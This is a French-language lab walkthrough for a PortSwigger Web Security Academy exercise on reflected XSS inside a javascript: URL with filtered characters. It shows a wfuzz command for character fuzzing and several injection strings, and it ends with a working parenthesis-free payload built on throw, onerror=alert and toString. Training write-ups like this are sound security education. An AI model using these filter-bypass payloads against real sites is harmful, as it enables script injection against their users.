---
icon: code
---

# XSS dans une URL JavaScript avec caractères limités

### Reflected XSS in a JavaScript URL with some characters blocked

{% embed url="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-url-some-characters-blocked" %}

#### Objectif

Exploiter une vulnérabilité XSS réfléchie dans une URL `javascript:` pour faire apparaître `alert` contenant la chaîne `1337` (la chaîne `1337` doit être présente quelque part dans le message).

L'application reflète notre entrée dans une URL JavaScript. À première vue le défi paraît simple, mais l’application filtre certains caractères pour empêcher les attaques XSS. Il faut donc trouver un moyen d’échapper au contexte JavaScript malgré ces restrictions et déclencher `alert(...)` contenant `1337`.

<figure><img src="../../.gitbook/assets/image (380).png" alt=""><figcaption></figcaption></figure>

#### Analyse du code source observé

Dans le code source on trouve le lien suivant :

{% code overflow="wrap" %}
```javascript
<a href="javascript:fetch('/analytics', {method:'post',body:'/post%3fpostId%3d1'}).finally(_ => window.location = '/')">Back to Blog</a>
```
{% endcode %}

Après décodage URL on obtient :

{% code overflow="wrap" %}
```javascript
<a href="javascript:fetch('/analytics', {method:'post',body:'/post?postId=1'}).finally(_ => window.location = '/')">Back to Blog</a>
```
{% endcode %}

Cliquer sur _Back to Blog_ exécute cette URL JavaScript. En interceptant la requête, on voit qu’un appel est fait vers `/analytics`. Le paramètre `postId` est pris depuis l’URL (`/post?postId=...`) et reflété dans le corps de la requête analytics.

<figure><img src="../../.gitbook/assets/image (381).png" alt=""><figcaption></figcaption></figure>

#### Première tentative — casse du parsing

<figure><img src="../../.gitbook/assets/image (382).png" alt="" width="563"><figcaption></figcaption></figure>

En injectant une seule apostrophe le parsing est cassé (l’ID devient invalide) :

```javascript
2'},{x:'
```

L’apostrophe casse la structure, ce qui montre que la valeur est insérée dans un contexte où les quotes ont un impact.

<figure><img src="../../.gitbook/assets/image (383).png" alt="" width="563"><figcaption></figcaption></figure>

#### Fuzzing des caractères spéciaux

On a testé rapidement quels caractères spéciaux produisent une réponse valide (avec `wfuzz` et la liste `special-chars.txt`). Exemple de commande utilisée :

{% code overflow="wrap" %}
```bash
wfuzz -c -w /usr/share/SecLists/Fuzzing/special-chars.txt 'https://0a530041036b803fbb5cd40a009500a8.web-security-academy.net/post?postId=2FUZZ%27},{x:%27'
```
{% endcode %}

Les résultats montrent que `&` et `#` produisent un code 200 — ils sont acceptés par le parseur et permettent d’insérer des séquences qui ferment proprement la structure.

<figure><img src="../../.gitbook/assets/image (384).png" alt="" width="563"><figcaption></figcaption></figure>

Interprétation observée :

```javascript
post?postId=2&
```

<figure><img src="../../.gitbook/assets/image (385).png" alt=""><figcaption></figcaption></figure>

#### Construction d’un vecteur d’évasion

En fermant proprement la valeur et en insérant du code, on peut obtenir :

```javascript
post?postId=2&'},{x:''
```

<figure><img src="../../.gitbook/assets/image (386).png" alt=""><figcaption></figcaption></figure>

Ici `x` reste vide et la syntaxe est bien acceptée.

Ensuite on essaie d’ajouter un `alert` directement :

```javascript
post?postId=2&'},alert(1),{x:''
```

Mais les parenthèses `()` de `alert(1)` sont supprimées par le filtre — il faut donc contourner l’obligation d’utiliser `()`.

<figure><img src="../../.gitbook/assets/image (387).png" alt=""><figcaption></figcaption></figure>

#### Contournement sans parenthèses

On échappe l’usage des parenthèses et on utilise des expressions JavaScript plus créatives pour invoquer `alert` avec `1337` dans l’output. La charge utile finale utilisée est :

```javascript
2&'},x=x=>{throw/**/onerror=alert,1337},toString=x,window%2b'',{x:'
```

<figure><img src="../../.gitbook/assets/image (388).png" alt=""><figcaption></figcaption></figure>
